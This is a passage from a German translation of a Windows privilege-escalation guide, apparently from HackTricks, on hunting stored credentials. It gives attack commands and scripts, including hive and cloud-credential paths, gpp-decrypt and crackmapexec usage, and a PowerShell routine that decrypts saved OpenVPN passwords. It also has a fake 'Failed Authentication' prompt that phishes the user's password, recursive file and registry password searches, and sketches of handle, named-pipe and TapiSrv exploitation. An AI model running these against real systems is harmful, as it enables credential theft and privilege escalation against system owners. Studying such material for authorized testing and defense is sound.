<component name="Microsoft-Windows-Shell-Setup" publicKeyToken="31bf3856ad364e35" language="neutral" versionScope="nonSxS" processorArchitecture="amd64">
    <AutoLogon>
     <Password>U2VjcmV0U2VjdXJlUGFzc3dvcmQxMjM0Kgo==</Password>
     <Enabled>true</Enabled>
     <Username>Administrateur</Username>
    </AutoLogon>

    <UserAccounts>
     <LocalAccounts>
      <LocalAccount wcm:action="add">
       <Password>*SENSITIVE*DATA*DELETED*</Password>
       <Group>administrators;users</Group>
       <Name>Administrateur</Name>
      </LocalAccount>
     </LocalAccounts>
    </UserAccounts>
```

### <span class="translation-source-anchor" id="sam--system-backups"></span>Sicherungen von SAM und SYSTEM

```bash
# Usually %SYSTEMROOT% = C:\Windows
%SYSTEMROOT%\repair\SAM
%SYSTEMROOT%\System32\config\RegBack\SAM
%SYSTEMROOT%\System32\config\SAM
%SYSTEMROOT%\repair\system
%SYSTEMROOT%\System32\config\SYSTEM
%SYSTEMROOT%\System32\config\RegBack\system
```

Lesbare Sicherungsdateien für Windows-Imaging (`.wim`) können auch offline gespeicherte Hives von `SAM`, `SECURITY` und `SYSTEM` enthalten. Priorisieren Sie lokal zugängliche Sicherungs- oder Imageverzeichnisse und prüfen Sie die **Dateinamen der Imagebestandteile** , bevor Sie etwas extrahieren. Allein ein Dateiname mit der Endung `.wim` belegt nicht, dass Hives darin zugänglich sind; reguläre `install.wim`-, `boot.wim`- und Wiederherstellungsimages sind häufige Fehlspuren. Eine SMB-Freigabe ist ein separater Zugriffsweg und sollte nur überprüft werden, wenn diese Freigabe zum Prüfungsumfang gehört. Siehe Microsofts [Hinweise zu Windows-Images](https://learn.microsoft.com/en-us/windows-hardware/manufacture/desktop/work-with-windows-images) und [Referenz zu Registrierungsstrukturdateien](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-hives).

### <span class="translation-source-anchor" id="cloud-credentials"></span>Cloud-Anmeldedaten

```bash
#From user home
.aws\credentials
AppData\Roaming\gcloud\credentials.db
AppData\Roaming\gcloud\legacy_credentials
AppData\Roaming\gcloud\access_tokens.db
.azure\accessTokens.json
.azure\azureProfile.json
```

### <span class="translation-source-anchor" id="mcafee-sitelistxml"></span>McAfee-Standortliste.xml

Suchen Sie nach einer Datei namens **SiteList.xml**

### <span class="translation-source-anchor" id="cached-gpp-password"></span>Zwischengespeichertes GPP-Kennwort

Früher gab es eine Funktion, mit der über Gruppenrichtlinieneinstellungen (GPP) benutzerdefinierte lokale Administratorkonten auf einer Gruppe von Computern bereitgestellt werden konnten. Diese Methode wies jedoch erhebliche Sicherheitsmängel auf. Erstens konnten alle Domänenbenutzer auf die als XML-Dateien in SYSVOL gespeicherten Gruppenrichtlinienobjekte (GPOs) zugreifen. Zweitens konnten die in diesen GPPs enthaltenen Kennwörter, die mit AES256 und einem öffentlich dokumentierten Standardschlüssel verschlüsselt waren, von jedem authentifizierten Benutzer entschlüsselt werden. Dies stellte ein ernstes Risiko dar, da Benutzer dadurch erhöhte Berechtigungen erlangen konnten.

Um dieses Risiko zu mindern, wurde eine Funktion entwickelt, die nach lokal zwischengespeicherten GPP-Dateien mit einem nicht leeren Feld „cpassword“ sucht. Wird eine solche Datei gefunden, entschlüsselt die Funktion das Kennwort und gibt ein benutzerdefiniertes PowerShell-Objekt zurück. Dieses Objekt enthält Details zum GPP und zum Speicherort der Datei und erleichtert so die Erkennung und Behebung dieser Sicherheitslücke.

Suchen Sie in `C:\ProgramData\Microsoft\Group Policy\history` oder in _**C:\Documents und Settings\All Users\Application Data\Microsoft\Group Policy\history** (vor Windows Vista)_ nach diesen Dateien:

- Groups.xml
- Services.xml
- Scheduledtasks.xml
- DataSources.xml
- Printers.xml
- Drives.xml

**So entschlüsseln Sie das cPassword:**

```bash
#To decrypt these passwords you can decrypt it using
gpp-decrypt j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw
```

Mit crackmapexec Kennwörter abrufen:

```bash
crackmapexec smb 10.10.10.10 -u username -p pwd -M gpp_autologin
```

### <span class="translation-source-anchor" id="iis-web-config"></span>IIS-Webkonfiguration

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
type C:\Windows\Microsoft.NET\Framework644.0.30319\Config\web.config | findstr connectionString
C:\inetpub\wwwroot\web.config
```

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
Get-Childitem –Path C:\xampp\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

Beispiel einer web.config mit Anmeldedaten:

```xml
<authentication mode="Forms">
    <forms name="login" loginUrl="/admin">
        <credentials passwordFormat = "Clear">
            <user name="Administrator" password="SuperAdminPassword" />
        </credentials>
    </forms>
</authentication>
```

### <span class="translation-source-anchor" id="backup-archives-in-an-iis-webroot"></span>Sicherungsarchive in einem IIS-Webstammverzeichnis

Ein altes ZIP-Sicherungsarchiv, das direkt in einem bereitgestellten Webstammverzeichnis abgelegt wurde, kann frühere Konfigurationsdateien und wiederverwendbare Anmeldedaten offenlegen. Prüfen Sie den konfigurierten physischen Pfad der Website und ob das Archiv tatsächlich über HTTP erreichbar ist, bevor Sie es als Sicherheitsrisiko einstufen. Der Standardpfad `C:\inetpub\wwwroot` ist lediglich ein möglicher Speicherort. Eine schnelle lokale Bestandsaufnahme kann Dateinamen und -größen auflisten, ohne die Archive zu öffnen:

```powershell
Get-ChildItem -LiteralPath 'C:\inetpub\wwwroot' -File -Filter '*.zip' -ErrorAction SilentlyContinue |
  Where-Object Name -Match 'backup' | Select-Object Name, Length
```

Der Name eines Archivs belegt weder, dass es ein Geheimnis enthält, noch, dass ein wiederhergestellter Anmeldenachweis höhere Berechtigungen verleiht.

### <span class="translation-source-anchor" id="openvpn-credentials"></span>OpenVPN-Anmeldedaten

```csharp
Add-Type -AssemblyName System.Security
$keys = Get-ChildItem "HKCU:\Software\OpenVPN-GUI\configs"
$items = $keys | ForEach-Object {Get-ItemProperty $_.PsPath}

foreach ($item in $items)
{
  $encryptedbytes=$item.'auth-data'
  $entropy=$item.'entropy'
  $entropy=$entropy[0..(($entropy.Length)-2)]

  $decryptedbytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
    $encryptedBytes,
    $entropy,
    [System.Security.Cryptography.DataProtectionScope]::CurrentUser)

  Write-Host ([System.Text.Encoding]::Unicode.GetString($decryptedbytes))
}
```

### <span class="translation-source-anchor" id="logs"></span>Protokolle

```bash
# IIS
C:\inetpub\logs\LogFiles\*

#Apache
Get-Childitem –Path C:\ -Include access.log,error.log -File -Recurse -ErrorAction SilentlyContinue
```

### <span class="translation-source-anchor" id="ask-for-credentials"></span>Nach Zugangsdaten fragen

Du kannst den Benutzer jederzeit **bitten, seine Zugangsdaten oder sogar die Zugangsdaten eines anderen Benutzers einzugeben** , wenn du glaubst, dass er sie kennen könnte (beachte, dass es wirklich **riskant** ist, den Client direkt nach den **Zugangsdaten** zu **fragen** ):

```bash
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\'+[Environment]::UserName,[Environment]::UserDomainName); $cred.getnetworkcredential().password
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\\'+'anotherusername',[Environment]::UserDomainName); $cred.getnetworkcredential().password

#Get plaintext
$cred.GetNetworkCredential() | fl
```

### <span class="translation-source-anchor" id="possible-filenames-containing-credentials"></span>**Mögliche Dateinamen, die Zugangsdaten enthalten**

Bekannte Dateien, die vor einiger Zeit **Passwörter** im **Klartext** oder als **Base64** enthielten

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
*.psafe3
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

#### <span class="translation-source-anchor" id="filename-list-variant-without-the-password-safe-extension"></span>Variante der Dateinamensliste ohne die Password-Safe-Erweiterung

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

Password-Safe-Datenbanken der Version 3 verwenden üblicherweise die Erweiterung `.psafe3`. Betrachte einen passenden Dateinamen als Hinweis auf einen verschlüsselten Tresor; sein Vorhandensein belegt nicht, dass du ihn lesen, entsperren oder gespeicherte Zugangsdaten verwenden kannst. Prüfe bei der Suche nach Speicherorten solcher Dateien zugängliche Benutzerprofile und konfigurierte Dateifreigabe-Stammverzeichnisse.

Eine lesbare KeePass-Datei `.kdbx` ist ebenfalls nur ein Hinweis auf einen verschlüsselten Tresor. Zum Entsperren benötigst du das tatsächliche Master-Passwort sowie alle konfigurierten Schlüsseldatei- oder Kontofaktoren. Wenn eine autorisierte Prüfung in einem Eintrag ein LM:NT-Hash-Paar findet, überprüfe das angegebene Konto und ob der NT-Hash aktuell ist und vom NTLM-Dienst des Ziels akzeptiert wird, bevor du [Pass-the-Hash](../ntlm/README.md#pass-the-hash) in Betracht ziehst. Ein Tresoreintrag gewährt für sich allein keine Administrator- oder SYSTEM-Rechte; auch der Fernzugriff auf den Dienst, die Kontoberechtigungen und ein gegebenenfalls erforderlicher separater Schritt zur Dienstausführung müssen gegeben sein. Das Inventar sollte den Tresorpfad und die Lesbarkeit angeben, nicht die Datenbank oder gespeicherte Zugangsdaten ausgeben.

Durchsuche alle vorgeschlagenen Dateien:

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == *.psafe3 == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

#### <span class="translation-source-anchor" id="search-command-variant-without-the-password-safe-extension"></span>Variante des Suchbefehls ohne die Password-Safe-Erweiterung

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

```
Get-Childitem –Path C:\ -Include *unattend*,*sysprep* -File -Recurse -ErrorAction SilentlyContinue | where {($_.Name -like "*.xml" -or $_.Name -like "*.txt" -or $_.Name -like "*.ini")}
```

### <span class="translation-source-anchor" id="credentials-in-the-recyclebin"></span>Zugangsdaten im Papierkorb

Du solltest auch den Papierkorb nach darin enthaltenen Zugangsdaten durchsuchen

Prüfe zugängliche Einträge im Papierkorb auf gelöschte Sicherungen und Konfigurationsarchive sowie auf Dateien, deren Namen ausdrücklich auf Zugangsdaten hinweisen. Eine nützliche Sicherung im Format `.7z`, `.zip` oder `.rar` kann Monate alt sein und einen gewöhnlichen Dateinamen haben. Windows speichert den ursprünglichen Pfad und den Löschzeitpunkt in einem `$I`-Datensatz und die gelöschte Datei im dazugehörigen `$R`-Eintrag; prüfe die Metadaten und den Lesezugriff der aktuellen Identität, bevor du ein Archiv öffnest. Die Sichtbarkeit hängt vom Volume, der Benutzer-SID und den Dateiberechtigungen ab. Eine leere Auflistung beweist daher nicht, dass keine wiederherstellbare Sicherung vorhanden ist. Betrachte einen Archivnamen als Kandidaten für eine Prüfung, nicht als Beweis dafür, dass das Archiv ein gültiges Geheimnis enthält.

Eine zugängliche gelöschte `.pfx`-Datei kann ebenfalls ein Hinweis auf **Codesignierung** sein. Wenn der private Schlüssel zugänglich ist, kann damit ein geändertes PowerShell-Skript signiert werden; [PowerShell erfordert ein Codesignaturzertifikat mit privatem Schlüssel](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/set-authenticodesignature), und [AppLocker-Herausgeberregeln prüfen die Identität des Signierers und den Geltungsbereich der Regel](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/understanding-the-publisher-rule-condition-in-applocker). Eine kontoübergreifende Ausführung setzt voraus, dass die aktuelle Identität das betreffende Skript ändern kann, eine wirksame Regel die resultierende Signatur für das Skript und das Zielkonto akzeptiert und eine geplante Aufgabe oder ein anderer Prozess mit höheren Berechtigungen das Skript tatsächlich ausführt. Ein `.pfx`-Dateiname, ein Zertifikatsinhaber oder ein beschreibbares Skript allein belegt diese Abfolge nicht. Prüfen Sie Metadaten, ACLs, Richtlinien und den geplanten Befehl, bevor Sie auf privates Schlüsselmaterial zugreifen oder die Aufgabe auslösen.

Prüfen Sie außerdem zugängliche Datenbanken von Messaging-Client-Profilen, Notizen und empfangene Dateien auf Hinweise zu Zugangsdaten. Ein BitLocker-Wiederherstellungsschlüsselexport kann als HTML- oder TXT-Datei gespeichert sein, manchmal in einem benannten Sicherungsarchiv. Solches Material kann den Zugriff auf ein separates verschlüsseltes Datenvolume ermöglichen, das ältere Sicherungen enthält. Prüfen Sie das Volume und das Archiv nur, wenn Sie dazu berechtigt sind. Enthält eine Sicherung `NTDS.dit`, ist für die Offline-Wiederherstellung von Domänenanmeldedaten auch die passende `SYSTEM`-Hive erforderlich, wie im [Workflow für Sicherungen und privilegierte Gruppen](../active-directory-methodology/privileged-groups-and-token-privileges.md) beschrieben. Dateinamen und ein gesperrtes Volume allein belegen nicht, dass ein verwendbarer Wiederherstellungsschlüssel oder eine Domänensicherung vorhanden ist.

Um von mehreren Programmen gespeicherte **Kennwörter wiederherzustellen** , können Sie Folgendes verwenden: [http://www.nirsoft.net/password_recovery_tools.html](http://www.nirsoft.net/password_recovery_tools.html)

### <span class="translation-source-anchor" id="inside-the-registry"></span>In der Registrierung

**Weitere mögliche Registrierungsschlüssel mit Anmeldedaten**

```bash
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
reg query "HKCU\Software\TightVNC\Server"
reg query "HKCU\Software\OpenSSH\Agent\Key"
```

[**OpenSSH-Schlüssel aus der Registrierung extrahieren.**](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)

### <span class="translation-source-anchor" id="browsers-history"></span>Browserverlauf

Sie sollten nach Datenbanken suchen, in denen Kennwörter von **Chrome oder Firefox** gespeichert sind.\
Sie sollten nach Datenbanken suchen, in denen Kennwörter von **Chrome, Edge oder Firefox** gespeichert sind.\
Prüfen Sie auch den Verlauf, die Lesezeichen und die Favoriten der Browser, da dort möglicherweise **Kennwörter gespeichert sind** .

Im üblichen Edge-Profil **Default** des aktuellen Benutzers befindet sich `Login Data` unter `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default`, während `Local State` im übergeordneten Verzeichnis `User Data` liegt. [Microsoft dokumentiert den Standardspeicherort des Profils](https://learn.microsoft.com/en-us/deployedge/edge-learnmore-create-user-directory-vars); ein anderes Profil oder eine `UserDataDir`-Richtlinie kann den Speicherort ändern. Das Vorhandensein von Dateien ist lediglich ein Hinweis auf einen Speicherort für Anmeldedaten: Vergewissern Sie sich, dass die Dateien lesbar sind, der DPAPI-Kontext des betreffenden Benutzers oder anderes autorisiertes Schlüsselmaterial verfügbar ist und eine gespeicherte Anmeldung zu einem Konto mit höheren Berechtigungen gehört. Eine reine Pfadermittlung erfordert weder das Öffnen der Datenbank noch die Ausgabe entschlüsselter Kennwörter.

Für Firefox [dokumentiert Mozilla](https://support.mozilla.org/en-US/kb/recovering-important-data-from-an-old-profile), dass `key4.db` und `logins.json` eines Profils die zusammengehörigen Schlüssel- und verschlüsselten Anmeldedateien sind. Ihr Vorhandensein ist lediglich ein Hinweis: Prüfen Sie, ob beide Dateien lesbar sind, ob gespeicherte Einträge vorhanden sind und ob ein Primärpasswort den Schlüssel schützt, bevor Sie zu dem Schluss kommen, dass die Anmeldedaten verwendet werden können. Gehört ein wiederhergestelltes Anmeldekennwort zu einem Domänenkonto, prüfen Sie die effektiven Gruppensteuerungsrechte dieses Kontos und separat die [LAPS-Berechtigungen zum Lesen oder Entschlüsseln von Kennwörtern](../active-directory-methodology/laps.md) der Gruppe. Browser-Artefakte allein belegen keinen Weg zu Administratorrechten.

Tools zum Extrahieren von Kennwörtern aus Browsern:

- Mimikatz: `dpapi::chrome`
- [**SharpWeb**](https://github.com/djhohnstein/SharpWeb)
- [**SharpChromium**](https://github.com/djhohnstein/SharpChromium)
- [**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI)

### <span class="translation-source-anchor" id="com-dll-overwriting"></span>**Überschreiben von COM-DLLs**

**Das Component Object Model (COM)** ist eine Technologie des Windows-Betriebssystems, die eine **Kommunikation** zwischen Softwarekomponenten in verschiedenen Programmiersprachen ermöglicht. Jede COM-Komponente wird **über eine Klassen-ID (CLSID) identifiziert** , und jede Komponente stellt Funktionen über eine oder mehrere Schnittstellen bereit, die anhand von Schnittstellen-IDs (IIDs) identifiziert werden.

COM-Klassen und -Schnittstellen werden in der Registrierung unter **HKEY\CLASSES\ROOT\CLSID** bzw. **HKEY\CLASSES\ROOT\Interface** definiert. Diese Registrierung entsteht durch Zusammenführen von **HKEY\LOCAL\MACHINE\Software\Classes** + **HKEY\CURRENT\USER\Software\Classes** = **HKEY\CLASSES\ROOT.**

In den CLSIDs dieser Registrierung finden Sie den untergeordneten Registrierungsschlüssel **InProcServer32** , der einen **Standardwert** enthält, der auf eine **DLL** verweist, sowie einen Wert namens **ThreadingModel** , der **Apartment** (Single-Threaded), **Free** (Multi-Threaded), **Both** (Single- oder Multi-Threaded) oder **Neutral** (threadneutral) sein kann.

![Browser-Verlauf – Überschreiben von COM-DLLs: In den CLSIDs dieser Registrierung finden Sie den untergeordneten Registrierungsschlüssel InProcServer32, der einen Standardwert enthält, der auf eine DLL verweist, sowie einen Wert...](<../../images/image (729).png>)

Wenn Sie grundsätzlich **eine der ausgeführten DLLs überschreiben** können, könnten Sie **Ihre Berechtigungen erweitern** , falls diese DLL von einem anderen Benutzer ausgeführt wird.

Weitere Informationen dazu, wie Angreifer COM-Hijacking als Persistenzmechanismus einsetzen, finden Sie hier:


{{#ref}}
com-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="generic-password-search-in-files-and-registry"></span>**Allgemeine Suche nach Passwörtern in Dateien und der Registrierung**

**Dateiinhalte durchsuchen**

```bash
cd C:\ & findstr /SI /M "password" *.xml *.ini *.txt
findstr /si password *.xml *.ini *.txt *.config
findstr /spin "password" *.*
```

**Nach einer Datei mit einem bestimmten Dateinamen suchen**

```bash
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*
where /R C:\ user.txt
where /R C:\ *.ini
```

**Die Registrierung nach Schlüsselnamen und Passwörtern durchsuchen**

```bash
REG QUERY HKLM /F "password" /t REG_SZ /S /K
REG QUERY HKCU /F "password" /t REG_SZ /S /K
REG QUERY HKLM /F "password" /t REG_SZ /S /d
REG QUERY HKCU /F "password" /t REG_SZ /S /d
```

### <span class="translation-source-anchor" id="tools-that-search-for-passwords"></span>Tools zur Passwortsuche

[**MSF-Credentials Plugin**](https://github.com/carlospolop/MSF-Credentials) **ist ein msf-** Plugin, das ich erstellt habe, um **automatisch alle Metasploit-POST-Module auszuführen, die auf dem Opfer nach Zugangsdaten suchen** .\
[**Winpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) sucht automatisch nach allen Dateien, die die auf dieser Seite erwähnten Passwörter enthalten.\
[**Lazagne**](https://github.com/AlessandroZ/LaZagne) ist ein weiteres hervorragendes Tool, um Passwörter aus einem System auszulesen.

Das Tool [**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) sucht nach **Sitzungen**, **Benutzernamen** und **Passwörtern** verschiedener Tools, die diese Daten im Klartext speichern (PuTTY, WinSCP, FileZilla, SuperPuTTY und RDP).

```bash
Import-Module path\to\SessionGopher.ps1;
Invoke-SessionGopher -Thorough
Invoke-SessionGopher -AllDomain -o
Invoke-SessionGopher -AllDomain -u domain.com\adm-arvanaghi -p s3cr3tP@ss
```

## <span class="translation-source-anchor" id="leaked-handlers"></span>Durchgesickerte Handler

Stellen Sie sich vor, dass **ein als SYSTEM ausgeführter Prozess einen neuen Prozess öffnet** (`OpenProcess()`) und ihm **vollen Zugriff** gewährt. Derselbe Prozess **erstellt außerdem einen neuen Prozess** (`CreateProcess()`) **mit geringen Berechtigungen, der jedoch alle geöffneten Handles des Hauptprozesses erbt**.\
Wenn Sie dann **vollen Zugriff auf den Prozess mit geringen Berechtigungen haben**, können Sie sich das **geöffnete Handle zum erstellten privilegierten Prozess** holen, das mit `OpenProcess()` geöffnet wurde, und **Shellcode einschleusen**.\
[Lesen Sie dieses Beispiel, um mehr darüber zu erfahren, **wie sich diese Schwachstelle erkennen und ausnutzen lässt**.](leaked-handle-exploitation.md)\
[Lesen Sie auch **diesen anderen Beitrag, der ausführlicher erklärt, wie sich weitere geerbte Handles von Prozessen und Threads mit unterschiedlichen Berechtigungsstufen testen und missbrauchen lassen (nicht nur mit Vollzugriff)**](http://dronesec.pw/blog/2019/08/22/exploiting-leaked-process-and-thread-handles/).

## <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Identitätsübernahme durch Named-Pipe-Clients

Gemeinsam genutzte Speichersegmente, sogenannte **Pipes**, ermöglichen die Kommunikation und Datenübertragung zwischen Prozessen.

Windows bietet eine Funktion namens **Named Pipes**, mit der nicht miteinander verbundene Prozesse Daten austauschen können, sogar über verschiedene Netzwerke hinweg. Dies ähnelt einer Client-Server-Architektur mit den Rollen **Named-Pipe-Server** und **Named-Pipe-Client**.

Wenn ein **Client** Daten über eine Pipe sendet, kann der **Server** , der die Pipe eingerichtet hat, die **Identität des** **Clients annehmen**, sofern er über die erforderlichen **SeImpersonate** -Berechtigungen verfügt. Wenn Sie einen **privilegierten Prozess** identifizieren, der über eine Pipe kommuniziert, die Sie nachbilden können, bietet sich die Möglichkeit, **höhere Berechtigungen zu erlangen** , indem Sie die Identität dieses Prozesses annehmen, sobald er mit der von Ihnen eingerichteten Pipe interagiert. Anleitungen zur Durchführung eines solchen Angriffs finden Sie [**hier**](named-pipe-client-impersonation.md) und [**hier**](#from-high-integrity-to-system).

Außerdem ermöglicht das folgende Tool, **die Kommunikation über eine Named Pipe mit einem Tool wie Burp abzufangen:** [**https://github.com/gabriel-sztejnworcel/pipe-intercept**](https://github.com/gabriel-sztejnworcel/pipe-intercept) **und mit diesem Tool lassen sich alle Pipes auflisten und anzeigen, um Privilegieneskalationen zu finden** [**https://github.com/cyberark/PipeViewer**](https://github.com/cyberark/PipeViewer)

## <span class="translation-source-anchor" id="telephony-tapsrv-remote-dword-write-to-rce"></span>Telephony tapsrv: Remote-DWORD-Schreibzugriff zu RCE

Der Telephony-Dienst (TapiSrv) stellt im Servermodus `\\pipe\\tapsrv` (MS-TRP) bereit. Ein entfernter, authentifizierter Client kann den asynchronen Ereignispfad auf Basis von Mailslots missbrauchen, um `ClientAttach` in einen beliebigen **4-Byte-Schreibzugriff** auf eine vorhandene Datei umzuwandeln, in die `NETWORK SERVICE` schreiben kann. Anschließend kann er Telephony-Administratorrechte erlangen und eine beliebige DLL als Dienst laden. Der vollständige Ablauf:

- `ClientAttach` mit `pszDomainUser`, das auf einen vorhandenen, beschreibbaren Pfad gesetzt ist → der Dienst öffnet die Datei mit `CreateFileW(..., OPEN_EXISTING)` und verwendet sie für asynchrone Ereignisschreibvorgänge.
- Jedes Ereignis schreibt den vom Angreifer kontrollierten Wert `InitContext` aus `Initialize` in dieses Handle. Registrieren Sie eine Leitungsanwendung mit `LRegisterRequestRecipient` (`Req_Func 61`), lösen Sie `TRequestMakeCall` (`Req_Func 121`) aus, rufen Sie die Daten mit `GetAsyncEvents` (`Req_Func 0`) ab und heben Sie anschließend die Registrierung auf bzw. fahren Sie den Dienst herunter, um deterministische Schreibvorgänge zu wiederholen.
- Fügen Sie sich selbst in `[TapiAdministrators]` in `C:\Windows\TAPI\tsec.ini` ein, verbinden Sie sich erneut und rufen Sie dann `GetUIDllName` mit einem beliebigen DLL-Pfad auf, um `TSPI_providerUIIdentify` als `NETWORK SERVICE` auszuführen.

Weitere Einzelheiten:

{{#ref}}
telephony-tapsrv-arbitrary-dword-write-to-rce.md
{{#endref}}

## <span class="translation-source-anchor" id="misc"></span>Verschiedenes

### <span class="translation-source-anchor" id="file-extensions-that-could-execute-stuff-in-windows"></span>Dateierweiterungen, mit denen sich unter Windows Aktionen ausführen lassen

Sehen Sie sich die Seite **[https://filesec.io/](https://filesec.io/)** an

### <span class="translation-source-anchor" id="protocol-handler--shellexecute-abuse-via-markdown-renderers"></span>Missbrauch von Protokollhandlern / ShellExecute über Markdown-Renderer

An `ShellExecuteExW` übergebene anklickbare Markdown-Links können gefährliche URI-Handler (`file:`, `ms-appinstaller:` oder beliebige registrierte Schemas) auslösen und vom Angreifer kontrollierte Dateien als aktueller Benutzer ausführen. Siehe:

{{#ref}}
../protocol-handler-shell-execute-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="monitoring-command-lines-for-passwords"></span>**Befehlszeilen auf Passwörter überwachen**

Wenn Sie als Benutzer eine Shell erhalten, können geplante Aufgaben oder andere Prozesse ausgeführt werden, die **Anmeldedaten in der Befehlszeile übergeben**. Das folgende Skript erfasst alle zwei Sekunden die Befehlszeilen von Prozessen, vergleicht den aktuellen Zustand mit dem vorherigen und gibt alle Unterschiede aus.

```bash
while($true)
{
  $process = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 1
  $process2 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Compare-Object -ReferenceObject $process -DifferenceObject $process2
}
```

## <span class="translation-source-anchor" id="stealing-passwords-from-processes"></span>Passwörter aus Prozessen stehlen

